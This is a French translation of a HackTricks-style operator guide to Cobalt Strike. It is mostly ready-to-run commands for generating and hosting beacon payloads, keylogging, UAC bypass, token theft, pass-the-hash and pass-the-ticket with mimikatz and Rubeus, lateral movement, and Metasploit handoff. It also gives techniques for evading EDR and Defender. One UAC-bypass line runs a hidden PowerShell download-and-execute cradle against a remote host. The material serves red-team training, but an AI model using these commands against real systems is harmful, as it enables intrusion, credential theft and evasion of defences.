# Cobalt Strike

{{#include ../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="listeners"></span>Écouteurs

### <span class="translation-source-anchor" id="c2-listeners"></span>Écouteurs C2

`Cobalt Strike -> Listeners -> Add/Edit` vous permet ensuite de choisir où écouter, quel type de beacon utiliser (http, dns, smb...) et plus encore.

### <span class="translation-source-anchor" id="peer2peer-listeners"></span>Écouteurs Peer2Peer

Les beacons de ces écouteurs n’ont pas besoin de communiquer directement avec le C2 ; ils peuvent communiquer avec lui par l’intermédiaire d’autres beacons.

`Cobalt Strike -> Listeners -> Add/Edit` vous devez ensuite sélectionner les beacons TCP ou SMB

* Le **beacon TCP configure un écouteur sur le port sélectionné**. Pour vous connecter à un beacon TCP, utilisez la commande `connect <ip> <port>` depuis un autre beacon
* Le **beacon SMB écoute sur un nom de canal nommé sélectionné**. Pour vous connecter à un beacon SMB, vous devez utiliser la commande `link [target] [pipe]`.

### <span class="translation-source-anchor" id="generate--host-payloads"></span>Générer et héberger des payloads

#### <span class="translation-source-anchor" id="generate-payloads-in-files"></span>Générer des payloads dans des fichiers

`Attacks -> Packages ->`

* **`HTMLApplication`** pour les fichiers HTA
* **`MS Office Macro`** pour un document Office contenant une macro
* **`Windows Executable`** pour un fichier .exe, .dll ou un .exe de service
* **`Windows Executable (S)`** pour un fichier .exe, .dll ou un .exe de service **stageless** (mieux vaut utiliser des payloads stageless que staged, car ils génèrent moins d’IoCs)

#### <span class="translation-source-anchor" id="generate--host-payloads-1"></span>Générer et héberger des payloads

`Attacks -> Web Drive-by -> Scripted Web Delivery (S)` Cela génère un script/exécutable permettant de télécharger le beacon depuis Cobalt Strike dans des formats tels que bitsadmin, exe, powershell et python

#### <span class="translation-source-anchor" id="host-payloads"></span>Héberger des payloads

Si vous avez déjà le fichier que vous souhaitez héberger sur un serveur web, allez simplement dans `Attacks -> Web Drive-by -> Host File`, puis sélectionnez le fichier à héberger et la configuration du serveur web.

### <span class="translation-source-anchor" id="beacon-options"></span>Options du beacon

<details>
<summary>Options et commandes du beacon</summary>

```bash
# Execute local .NET binary
execute-assembly </path/to/executable.exe>
# Note that to load assemblies larger than 1MB, the 'tasks_max_size' property of the malleable profile needs to be modified.

# Screenshots
printscreen    # Take a single screenshot via PrintScr method
screenshot     # Take a single screenshot
screenwatch    # Take periodic screenshots of desktop
## Go to View -> Screenshots to see them

# keylogger
keylogger [pid] [x86|x64]
## View > Keystrokes to see the keys pressed

# portscan
portscan [pid] [arch] [targets] [ports] [arp|icmp|none] [max connections] # Inject portscan action inside another process
portscan [targets] [ports] [arp|icmp|none] [max connections]

# Powershell
## Import Powershell module
powershell-import C:\path\to\PowerView.ps1
powershell-import /root/Tools/PowerSploit/Privesc/PowerUp.ps1
powershell <just write powershell cmd here> # Uses the highest supported PowerShell version (not OPSEC-friendly)
powerpick <cmdlet> <args> # This creates a sacrificial process specified by spawnto, and injects UnmanagedPowerShell into it for better opsec (not logging)
powerpick Invoke-PrivescAudit | fl
psinject <pid> <arch> <commandlet> <arguments> # This injects UnmanagedPowerShell into the specified process to run the PowerShell cmdlet.


# User impersonation
## Token generation with creds
make_token [DOMAIN\user] [password] #Create token to impersonate a user in the network
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token generated with make_token
## The use of make_token generates event 4624: An account was successfully logged on.  This event is very common in a Windows domain, but can be narrowed down by filtering on the Logon Type.  As mentioned above, it uses LOGON32_LOGON_NEW_CREDENTIALS which is type 9.

# UAC Bypass
elevate svc-exe <listener>
elevate uac-token-duplication <listener>
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"

## Steal token from pid
## Like make_token but stealing the token from a process
steal_token [pid] # Also, this is useful for network actions, not local actions
## From the API documentation we know that this logon type "allows the caller to clone its current token". This is why the Beacon output says Impersonated <current_username> - it's impersonating our own cloned token.
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token from steal_token

## Launch process with nwe credentials
spawnas [domain\username] [password] [listener] #Do it from a directory with read access like: cd C:\
## Like make_token, this will generate Windows event 4624: An account was successfully logged on but with a logon type of 2 (LOGON32_LOGON_INTERACTIVE).  It will detail the calling user (TargetUserName) and the impersonated user (TargetOutboundUserName).

## Inject into process
inject [pid] [x64|x86] [listener]
## From an OpSec point of view: Don't perform cross-platform injection unless you really have to (e.g. x86 -> x64 or x64 -> x86).

## Pass the hash
## This modification process requires patching of LSASS memory which is a high-risk action, requires local admin privileges and not all that viable if Protected Process Light (PPL) is enabled.
pth [pid] [arch] [DOMAIN\user] [NTLM hash]
pth [DOMAIN\user] [NTLM hash]

## Pass the hash through mimikatz
mimikatz sekurlsa::pth /user:<username> /domain:<DOMAIN> /ntlm:<NTLM HASH> /run:"powershell -w hidden"
## Without /run, Mimikatz spawns cmd.exe; an interactive desktop user may see the shell (SYSTEM sessions are not normally visible)
steal_token <pid> #Steal token from process created by mimikatz

## Pass the ticket
## Request a ticket
execute-assembly /root/Tools/SharpCollection/Seatbelt.exe -group=system
execute-assembly C:\path\Rubeus.exe asktgt /user:<username> /domain:<domain> /aes256:<aes_keys> /nowrap /opsec
## Create a new logon session to use with the new ticket (to not overwrite the compromised one)
make_token <domain>\<username> DummyPass
## Write the ticket on the attacker machine from a PowerShell session and load it
[System.IO.File]::WriteAllBytes("C:\Users\Administrator\Desktop\jkingTGT.kirbi", [System.Convert]::FromBase64String("[...ticket...]"))
kerberos_ticket_use C:\Users\Administrator\Desktop\jkingTGT.kirbi

## Pass the ticket from SYSTEM
## Generate a new process with the ticket
execute-assembly C:\path\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES KEY> /nowrap /opsec /createnetonly:C:\Windows\System32\cmd.exe
## Steal the token from that process
steal_token <pid>

## Extract ticket + Pass the ticket
### List tickets
execute-assembly C:\path\Rubeus.exe triage
### Dump an interesting ticket by LUID
execute-assembly C:\path\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
### Create new logon session, note luid and processid
execute-assembly C:\path\Rubeus.exe createnetonly /program:C:\Windows\System32\cmd.exe
### Insert ticket in generate logon session
execute-assembly C:\path\Rubeus.exe ptt /luid:0x92a8c /ticket:[...base64-ticket...]
### Finally, steal the token from that new process
steal_token <pid>

# Lateral Movement
## If a token was created it will be used
jump [method] [target] [listener]
## Methods:
## psexec                    x86   Use a service to run a Service EXE artifact
## psexec64                  x64   Use a service to run a Service EXE artifact
## psexec_psh                x86   Use a service to run a PowerShell one-liner
## winrm                     x86   Run a PowerShell script via WinRM
## winrm64                   x64   Run a PowerShell script via WinRM
## wmi_msbuild               x64   WMI lateral movement with an MSBuild inline C# task (OPSEC)


remote-exec [method] [target] [command] # remote-exec doesn't return output
## Methods:
## psexec                          Remote execute via Service Control Manager
## winrm                           Remote execute via WinRM (PowerShell)
## wmi                             Remote execute via WMI

## To execute a beacon with wmi (it isn't in the jump command) just upload the beacon and execute it
beacon> upload C:\Payloads\beacon-smb.exe
beacon> remote-exec wmi srv-1 C:\Windows\beacon-smb.exe


# Pass session to Metasploit - Through listener
## On the Metasploit host
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse_http
msf6 exploit(multi/handler) > set LHOST eth0
msf6 exploit(multi/handler) > set LPORT 8080
msf6 exploit(multi/handler) > exploit -j

## On cobalt: Listeners > Add and set the Payload to Foreign HTTP. Set the Host to 10.10.5.120, the Port to 8080 and click Save.
beacon> spawn metasploit
## You can only spawn x86 Meterpreter sessions with the foreign listener.

# Pass session to Metasploit - Through shellcode injection
## On metasploit host
msfvenom -p windows/x64/meterpreter_reverse_http LHOST=<IP> LPORT=<PORT> -f raw -o /tmp/msf.bin
## Run msfvenom and prepare the multi/handler listener

## Copy bin file to cobalt strike host
ps
shinject <pid> x64 C:\Payloads\msf.bin #Inject metasploit shellcode in a x64 process

# Pass metasploit session to cobalt strike
## Generate stageless Beacon shellcode: go to Attacks > Packages > Windows Executable (S), select the listener, choose Raw output, and enable the x64 payload.
## Use post/windows/manage/shellcode_inject in metasploit to inject the generated cobalt srike shellcode


# Pivoting
## Open a socks proxy in the teamserver
beacon> socks 1080

# SSH connection
beacon> ssh 10.10.17.12:22 username password
```

</details>

### <span class="translation-source-anchor" id="custom-implants--linux-beacons"></span>Implants personnalisés / Beacons Linux

- Un agent personnalisé doit seulement parler le protocole HTTP/S du Team Server de Cobalt Strike (profil C2 malleable par défaut) pour s’enregistrer, envoyer ses messages de présence et recevoir des tâches. Implémentez les mêmes URI, en-têtes et mécanismes de chiffrement des métadonnées définis dans le profil afin de réutiliser l’interface de Cobalt Strike pour l’envoi des tâches et l’affichage des résultats.<sup>[[1]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>
- Un script Aggressor (par exemple, `CustomBeacon.cna`) peut encapsuler la génération de payloads pour le beacon non-Windows, afin que les opérateurs puissent sélectionner l’écouteur et produire des payloads ELF directement depuis l’interface graphique.
- Exemples de gestionnaires de tâches Linux exposés au Team Server : `sleep`, `cd`, `pwd`, `shell` (exécuter des commandes arbitraires), `ls`, `upload`, `download` et `exit`. Ils correspondent aux ID de tâche attendus par le Team Server et doivent être implémentés côté serveur pour renvoyer les résultats au format approprié.
- La prise en charge des BOF sous Linux peut être ajoutée en chargeant des Beacon Object Files en mémoire avec [ELFLoader de TrustedSec](https://github.com/trustedsec/ELFLoader) (qui prend également en charge les BOF de style Outflank), ce qui permet d’exécuter des opérations modulaires de post-exploitation dans le contexte et avec les privilèges de l’implant, sans créer de nouveaux processus.<sup>[[2]](#references)[[3]](#references)</sup>
  Pour en savoir plus sur les formats de chargeur Linux et les limites liées aux processus, avec un exemple distinct d’envoi de tâches BOF, consultez [Formats de chargeur BOF Linux et limites des processus](../linux-hardening/post-exploitation/linux-fileless-execution.md#linux-bof-loader-formats-and-process-boundaries).
- Intégrez un gestionnaire SOCKS au beacon personnalisé pour conserver sous Linux les mêmes capacités de pivotement que sous Windows : lorsque l’opérateur exécute `socks <port>`, l’implant doit ouvrir un proxy local afin d’acheminer les outils de l’opérateur à travers l’hôte Linux compromis vers les réseaux internes.

## OPSEC

### Execute-Assembly

**`execute-assembly`** utilise un **processus sacrificiel** et l’injection de processus à distance pour exécuter le programme indiqué. Cette technique est très bruyante, car l’injection dans un processus fait appel à certaines API Windows que tous les EDR surveillent. Cependant, certains outils personnalisés permettent de charger un élément dans le même processus :

- [https://github.com/anthemtotheego/InlineExecute-Assembly](https://github.com/anthemtotheego/InlineExecute-Assembly)
- [https://github.com/kyleavery/inject-assembly](https://github.com/kyleavery/inject-assembly)
- Dans Cobalt Strike, vous pouvez aussi utiliser les BOF (Beacon Object Files) : [https://github.com/CCob/BOF.NET](https://github.com/CCob/BOF.NET)

Le script Aggressor `https://github.com/outflanknl/HelpColor` créera la commande `helpx` dans Cobalt Strike, qui ajoutera des couleurs aux commandes pour indiquer si elles sont des BOF (vert), si elles utilisent Frok&Run (jaune), ou si elles reposent sur ProcessExecution, l’injection ou une technique similaire (rouge). Cela permet de repérer les commandes les plus discrètes.

### <span class="translation-source-anchor" id="modern-in-process-post-execution"></span>Post-exécution moderne en mémoire

Les versions récentes proposent deux autres solutions lorsque les limites d’un BOF COFF classique sont trop contraignantes :

- **Beacon Interpreter** compile le code C sur le Team Server en bytecode intermédiaire et l’exécute dans une machine virtuelle intégrée à Beacon. Le bytecode reste une donnée plutôt que du code natif exécutable, ce qui évite l’allocation supplémentaire de mémoire exécutable et la transition d’autorisations RW vers RX normalement nécessaires au chargement d’un BOF. Les scripts peuvent importer l’API Beacon et déclarer des prototypes de résolution dynamique de fonctions (DFR) de style BOF.
- **BOF-PE** charge un EXE ou une DLL complet dans le Beacon actuel. Ce format prend en charge les imports PE standard, la gestion des exceptions, un C++ plus riche et les bibliothèques externes, tout en conservant l’API Beacon. Cette solution est plus lourde qu’un petit BOF COFF : choisissez-la uniquement lorsque son environnement d’exécution supplémentaire est utile.

```bash
# Compile a C script on the Team Server and execute its bytecode
beacon-interpreter /path/to/script.c

# Execute a BOF-PE in the current Beacon
inline-execute-pe /path/to/tool.x64.exe
```

Ces mécanismes réduisent les signaux liés au chargeur, mais pas la télémétrie produite par les actions du script ou les appels à l’API Windows.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="act-as-the-user"></span>Agir en tant qu’utilisateur

Vous pouvez vérifier des événements comme `Seatbelt.exe LogonEvents ExplicitLogonEvents PoweredOnEvents` :

- Sécurité EID 4624 - Vérifiez toutes les ouvertures de session interactives pour connaître les heures habituelles d’activité.
- Système EID 12,13 - Vérifiez la fréquence des arrêts/démarrages/mises en veille.
- Sécurité EID 4624/4625 - Vérifiez les tentatives NTLM entrantes valides/invalides.
- Sécurité EID 4648 - Cet événement est créé lorsque des identifiants en clair sont utilisés pour ouvrir une session. Si un processus l’a généré, le binaire contient potentiellement les identifiants en clair dans un fichier de configuration ou dans le code.

Lorsque vous utilisez `jump` depuis Cobalt Strike, il est préférable d’utiliser la méthode `wmi_msbuild` pour que le nouveau processus paraisse plus légitime.

### <span class="translation-source-anchor" id="use-computer-accounts"></span>Utiliser des comptes d’ordinateur

Il est courant que les défenseurs surveillent les comportements inhabituels générés par les utilisateurs et **excluent de leur surveillance les comptes de service et les comptes d’ordinateur comme `*$`**. Vous pourriez utiliser ces comptes pour effectuer des déplacements latéraux ou une élévation de privilèges.

### <span class="translation-source-anchor" id="use-stageless-payloads"></span>Utiliser des charges utiles sans étape intermédiaire

Les charges utiles sans étape intermédiaire sont moins bruyantes que celles avec étapes intermédiaires, car elles n’ont pas besoin de télécharger une deuxième étape depuis le serveur C2. Cela signifie qu’elles ne génèrent aucun trafic réseau après la connexion initiale, ce qui les rend moins susceptibles d’être détectées par les défenses fondées sur le réseau.

### <span class="translation-source-anchor" id="tokens--token-store"></span>Jetons et magasin de jetons

Soyez prudent lorsque vous volez ou générez des jetons, car un EDR peut énumérer les jetons de thread et détecter **un jeton appartenant à un autre utilisateur**, voire à SYSTEM, au sein du processus.

Cela permet de stocker les jetons **par beacon**, de sorte qu’il n’est pas nécessaire de voler le même jeton encore et encore. C’est utile pour les déplacements latéraux ou lorsque vous devez utiliser plusieurs fois un jeton volé :

- `token-store steal <pid>`
- `token-store steal-and-use <pid>`
- token-store show
- `token-store use <id>`
- `token-store remove <id>`
- token-store remove-all

Lors d’un déplacement latéral, il est généralement préférable de **voler un jeton plutôt que d’en générer un nouveau** ou d’effectuer une attaque pass-the-hash.

### <span class="translation-source-anchor" id="guardrails"></span>Garde-fous

Cobalt Strike dispose d’une fonctionnalité appelée **Guardrails** qui aide à empêcher l’utilisation de certaines commandes ou actions susceptibles d’être détectées par les défenseurs. Les garde-fous peuvent être configurés pour bloquer des commandes spécifiques, telles que `make_token`, `jump`, `remote-exec` et d’autres commandes couramment utilisées pour les déplacements latéraux ou l’élévation de privilèges.

De plus, le dépôt [https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks](https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks) contient également des vérifications et des idées à prendre en compte avant d’exécuter une charge utile.

### <span class="translation-source-anchor" id="tickets-encryption"></span>Chiffrement des tickets

Dans un environnement AD, faites attention au chiffrement des tickets. Par défaut, certains outils utilisent le chiffrement RC4 pour les tickets Kerberos, moins sécurisé que le chiffrement AES, lequel est utilisé par défaut dans les environnements à jour. Les défenseurs qui surveillent les algorithmes de chiffrement faibles peuvent détecter cela.

### <span class="translation-source-anchor" id="avoid-defaults"></span>Éviter les valeurs par défaut

Lorsque vous utilisez Cobalt Strike, par défaut, les tubes SMB portent le nom `msagent_####` et `"status_####`. Modifiez ces noms. Il est possible de vérifier les noms des tubes existants depuis Cobalt Strike à l’aide de la commande : `ls \\.\pipe\`

De plus, avec les sessions SSH, un tube appelé `\\.\pipe\postex_ssh_####` est créé. Modifiez-le avec `set ssh_pipename "<new_name>";`.

De même, dans une attaque d’exploitation post-exploitation, les tubes `\\.\pipe\postex_####` peuvent être modifiés avec `set pipename "<new_name>"`.

Dans les profils Cobalt Strike, vous pouvez également modifier des éléments comme :

- Éviter d’utiliser `rwx`
- Le fonctionnement de l’injection de processus (les API utilisées) dans le bloc `process-inject {...}`
- Le fonctionnement de « fork and run » dans le bloc `post-ex {…}`
- La durée de mise en veille
- La taille maximale des binaires chargés en mémoire
- L’empreinte mémoire et le contenu des DLL avec le bloc `stage {...}`
- Le trafic réseau

### <span class="translation-source-anchor" id="sleepmask-and-beacongate"></span>Sleepmask et BeaconGate

Un Sleepmask transforme Beacon et ses allocations de tas suivies lorsqu’il est inactif, puis les restaure pour l’exécution des tâches. Les versions actuelles proposent un comportement évasif par défaut, mais les BOF Sleepmask personnalisés restent utiles lorsque la disposition de la mémoire, les allocations ou les exigences relatives à la pile d’appels diffèrent. Depuis la version 4.13, le Sleepmask par défaut usurpe également l’adresse de retour des API relayées par BeaconGate.<sup>[[8]](#references)</sup>

**BeaconGate** étend cette conception au-delà de `Sleep` : les appels WinAPI sélectionnés sont représentés sous forme de structures `FUNCTION_CALL` et transmis au BOF Sleepmask, qui peut masquer Beacon pendant l’exécution de l’appel. Le profil peut activer le contrôle d’un groupe (`Comms`, `Core`, `Cleanup` ou `All`) ou uniquement de certaines API individuelles :<sup>[[9]](#references)</sup>

```text
stage {
    set sleep_mask "true";
    set syscall_method "Indirect";

    beacon_gate {
        VirtualAlloc;       # Routed through BeaconGate
        VirtualAllocEx;
        InternetConnectA;
    }
}
```

Pour une API répertoriée sous `beacon_gate`, le gate a priorité sur `syscall_method` ; les API qui ne sont pas répertoriées peuvent tout de même utiliser la méthode syscall configurée. `beacon_gate disable` et `beacon_gate enable` activent ou désactivent la fonctionnalité à l’exécution. Évitez d’activer `All` sans discernement : des commandes telles que `ps` appellent `OpenProcess`/`CloseHandle` de façon répétée et peuvent provoquer un pic d’utilisation du CPU lorsque chaque appel masque et démasque Beacon. Sleepmask-VS fournit un état Beacon/Sleepmask simulé afin de déboguer les gates personnalisés sans les tester à répétition sur un implant actif.<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="noisy-proc-injections"></span>Injections de processus bruyantes

L’injection de code dans un processus est généralement très bruyante, car **aucun processus ordinaire n’effectue généralement cette action et les façons de procéder sont très limitées**. Par conséquent, elle pourrait être détectée par des systèmes de détection fondés sur le comportement. De plus, elle pourrait également être détectée par des EDR qui analysent le réseau à la recherche de **threads contenant du code absent du disque** (bien que cela soit courant dans des processus comme les navigateurs qui utilisent la compilation JIT). Exemple : [https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2](https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2)

### <span class="translation-source-anchor" id="spawnas--pid-and-ppid-relationships"></span>Spawnas | relations entre PID et PPID

Lors du lancement d’un nouveau processus, il est important de **maintenir une relation parent-enfant normale** entre les processus pour éviter la détection. Si svchost.exec exécute iexplorer.exe, cela paraîtra suspect, car svchost.exe n’est pas un parent de iexplorer.exe dans un environnement Windows normal.

Par défaut, lorsqu’un nouveau beacon est lancé dans Cobalt Strike, un processus utilisant **`rundll32.exe`** est créé pour exécuter le nouvel écouteur. Cette méthode n’est pas très discrète et peut être facilement détectée par les EDR. De plus, `rundll32.exe` est exécuté sans aucun argument, ce qui le rend encore plus suspect.

La commande Cobalt Strike suivante permet de spécifier un autre processus pour lancer le nouveau beacon, afin de le rendre moins détectable :

```bash
spawnto x86 svchost.exe
```

Vous pouvez aussi modifier ce paramètre **`spawnto_x86` et `spawnto_x64`** dans un profil.

### <span class="translation-source-anchor" id="proxying-attackers-traffic"></span>Mise en proxy du trafic des attaquants

Les attaquants ont parfois besoin de pouvoir exécuter des outils localement, même sur des machines Linux, et de faire parvenir le trafic des victimes à l’outil (par exemple, pour un relais NTLM).

De plus, parfois, pour effectuer une attaque pass-the-hash ou pass-the-ticket, il est plus furtif pour l’attaquant **d’ajouter ce hash ou ce ticket à son propre processus LSASS localement**, puis de rebondir à partir de celui-ci au lieu de modifier un processus LSASS sur une machine victime.

Cependant, vous devez faire **attention au trafic généré**, car vous pourriez envoyer un trafic inhabituel (Kerberos ?) depuis votre processus de porte dérobée. Pour cela, vous pourriez rebondir vers un processus de navigateur (même si vous pourriez être repéré en vous injectant dans un processus, alors réfléchissez à une façon furtive de le faire).


### <span class="translation-source-anchor" id="avoiding-avs"></span>Éviter les antivirus

#### <span class="translation-source-anchor" id="avamsietw-bypass"></span>Contournement AV/AMSI/ETW

Consultez la page :


{{#ref}}
av-bypass.md
{{#endref}}


#### Artifact Kit

En général, vous pouvez trouver dans `/opt/cobaltstrike/artifact-kit` le code et les modèles précompilés (dans `/src-common`) des charges utiles que Cobalt Strike va utiliser pour générer les beacons binaires.

En utilisant [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) avec la porte dérobée générée (ou simplement avec le modèle compilé), vous pouvez trouver ce qui déclenche Defender. Il s’agit généralement d’une chaîne de caractères. Vous pouvez donc simplement modifier le code qui génère la porte dérobée afin que cette chaîne n’apparaisse pas dans le binaire final.

Après avoir modifié le code, exécutez simplement `./build.sh` depuis le même répertoire et copiez le dossier `dist-pipe/` dans le client Windows, à l’emplacement `C:\Tools\cobaltstrike\ArtifactKit`.

```
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .
```

N’oubliez pas de charger le script agressif `dist-pipe\artifact.cna` pour indiquer à Cobalt Strike d’utiliser les ressources du disque que nous voulons, et non celles qui sont chargées.

#### <span class="translation-source-anchor" id="resource-kit"></span>Kit de ressources

Le dossier ResourceKit contient les modèles des charges utiles basées sur des scripts de Cobalt Strike, notamment PowerShell, VBA et HTA.

En utilisant [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) avec les modèles, vous pouvez découvrir ce que Defender (AMSI, dans ce cas) n’apprécie pas et le modifier :

```
.\ThreatCheck.exe -e AMSI -f .\cobaltstrike\ResourceKit\template.x64.ps1
```

En modifiant les lignes détectées, on peut générer un modèle qui ne sera pas détecté.

N’oubliez pas de charger le script agressif `ResourceKit\resources.cna` pour indiquer à Cobalt Strike d’utiliser les ressources du disque que nous voulons, et non celles déjà chargées.

#### <span class="translation-source-anchor" id="function-hooks--syscall"></span>Hooks de fonctions | Syscall

Le hooking de fonctions est une méthode très courante utilisée par les EDR pour détecter les activités malveillantes. Cobalt Strike permet de contourner ces hooks en utilisant des **syscalls** plutôt que les appels standard de l’API Windows avec la configuration **`None`**, ou d’utiliser la version `Nt*` d’une fonction avec le paramètre **`Direct`**, ou encore de simplement sauter par-dessus la fonction `Nt*` avec l’option **`Indirect`** dans le profil malleable. Selon le système, une option peut être plus furtive qu’une autre.

Cela peut être défini dans le profil ou avec la commande **`syscall-method`**.

Cependant, cela peut aussi générer du bruit.

Une option offerte par Cobalt Strike pour contourner les hooks de fonctions consiste à supprimer ces hooks avec : [**unhook-bof**](https://github.com/Cobalt-Strike/unhook-bof).

Vous pouvez également vérifier quelles fonctions sont hookées avec [**https://github.com/Mr-Un1k0d3r/EDRs**](https://github.com/Mr-Un1k0d3r/EDRs) ou [**https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector**](https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector)




<details>
<summary>Commandes diverses de Cobalt Strike</summary>

```bash
cd C:\Tools\neo4j\bin
neo4j.bat console
http://localhost:7474/ --> Change password
execute-assembly C:\Tools\SharpHound3\SharpHound3\bin\Debug\SharpHound.exe -c All -d DOMAIN.LOCAL



# Change powershell
C:\Tools\cobaltstrike\ResourceKit
template.x64.ps1
# Change $var_code -> $polop
# $x --> $ar
cobalt strike --> script manager --> Load --> Cargar C:\Tools\cobaltstrike\ResourceKit\resources.cna

#artifact kit
cd  C:\Tools\cobaltstrike\ArtifactKit
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .


```

</details>



## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Cobalt Strike Linux Beacon (PoC d’implant personnalisé)](https://github.com/EricEsquivel/CobaltStrike-Linux-Beacon)
- [2] [ELFLoader et BOFs Linux de TrustedSec](https://github.com/trustedsec/ELFLoader)
- [3] [Modèle BOF nix d’Outflank](https://github.com/outflanknl/nix_bof_template)
- [4] [Analyse de Unit42 du chiffrement des métadonnées de Cobalt Strike](https://unit42.paloaltonetworks.com/cobalt-strike-metadata-encryption-decryption/)
- [5] [Journal SANS ISC sur le trafic Cobalt Strike](https://isc.sans.edu/diary/27968)
- [6] [cs-decrypt-metadata-py](https://blog.didierstevens.com/2021/10/22/new-tool-cs-decrypt-metadata-py/)
- [7] [CobaltStrikeParser de SentinelOne](https://github.com/Sentinel-One/CobaltStrikeParser)
- [8] [Cobalt Strike 4.13 : perdu dans la traduction](https://www.cobaltstrike.com/blog/cobalt-strike-413-lost-in-translation)
- [9] [Cobalt Strike 4.10 : à travers le BeaconGate](https://www.cobaltstrike.com/blog/cobalt-strike-410-through-the-beacongate?p=6046)
{{#include ../banners/hacktricks-training.md}}
